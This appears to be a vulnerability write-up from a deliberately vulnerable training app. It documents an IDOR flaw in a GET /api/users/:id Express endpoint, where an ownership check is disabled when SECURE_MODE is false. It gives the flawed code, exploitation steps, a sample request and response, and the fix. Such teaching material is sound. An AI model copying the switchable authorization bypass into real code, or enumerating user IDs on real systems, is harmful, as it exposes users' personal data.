# Insecure Direct Object Reference (IDOR)

## Summary
When `SECURE_MODE=false`, the user profile endpoint `GET /api/users/:id` does not enforce ownership. Any authenticated user can access any other user's profile by supplying their MongoDB ObjectId. The authorization check that restricts access to the resource owner or admin is disabled.

## Endpoint
`GET /api/users/:id`

## Vulnerable Code
**userController.js:**

```javascript
// GET /api/users/:id
// SECURE: Allows access only if same user OR admin.
// VULNERABILITY (SECURE_MODE=false): IDOR - no ownership check. Any authenticated user
// can access ANY user's profile by ID. Enables data disclosure (emails, usernames, etc).
exports.getUserById = async (req, res, next) => {
  try {
    const { id } = req.params;

    if (!req.user || !req.user.id) {
      return res.status(401).json({ message: 'Not authenticated.' });
    }

    if (!mongoose.Types.ObjectId.isValid(id)) {
      return res.status(400).json({ message: 'Invalid user id.' });
    }

    if (SECURE_MODE) {
      const isSelf = req.user.id === id;
      const isAdmin = req.user.role === 'admin';

      if (!isSelf && !isAdmin) {
        return res.status(403).json({ message: 'Forbidden: you may only access your own profile.' });
      }
    }

    const user = await User.findById(id);
    if (!user) {
      return res.status(404).json({ message: 'User not found.' });
    }

    return res.status(200).json({ user: sanitizeUser(user) });
  } catch (err) {
    console.error('getUserById error:', err);
    return res.status(500).json({ message: 'Unable to fetch user.' });
  }
};
```

## Exploitation Steps
1. Ensure `SECURE_MODE=false` in the backend environment.
2. Register and log in as a normal user to obtain a valid JWT.
3. Identify another user's ID (e.g., from URLs, error messages, enumeration, or predictable ObjectIds).
4. Send `GET /api/users/:id` with the target user's ID and a valid `Authorization: Bearer <token>` header.
5. The server skips the ownership check (`if (SECURE_MODE)` block does not run).
6. The response returns the target user's profile (username, email, role, timestamps).

## Payload
**Request:**
```
GET /api/users/674a1b2c3d4e5f678901234 HTTP/1.1
Authorization: Bearer <valid_jwt_token>
```

Replace `674a1b2c3d4e5f678901234` with a valid MongoDB ObjectId of another user.

## Result
The response includes the full profile of the requested user:
```json
{
  "user": {
    "id": "674a1b2c3d4e5f678901234",
    "username": "victim",
    "email": "victim@example.com",
    "role": "user",
    "createdAt": "...",
    "updatedAt": "..."
  }
}
```


## Impact
- Unauthorized disclosure of other users' emails, usernames, and account metadata.
- Enables mass enumeration by iterating over user IDs.
- Supports account takeover workflows (e.g., phishing using harvested emails).
- Violates least-privilege and data confidentiality expectations.

## Root Cause
The authorization logic that restricts access to the resource owner or admin is wrapped in `if (SECURE_MODE)`. When `SECURE_MODE=false`, the controller authenticates the user but never verifies that the requested `id` matches `req.user.id` or that the requester is an admin.

## Secure Mode Fix
When `SECURE_MODE=true`, the ownership check executes before returning data:

```javascript
if (SECURE_MODE) {
  const isSelf = req.user.id === id;
  const isAdmin = req.user.role === 'admin';

  if (!isSelf && !isAdmin) {
    return res.status(403).json({ message: 'Forbidden: you may only access your own profile.' });
  }
}
```

Only the profile owner or an admin can access the user profile; other users receive 403 Forbidden.

## CWE Mapping
- **CWE-639**: Authorization Bypass Through User-Controlled Key
- **CWE-284**: Improper Access Control
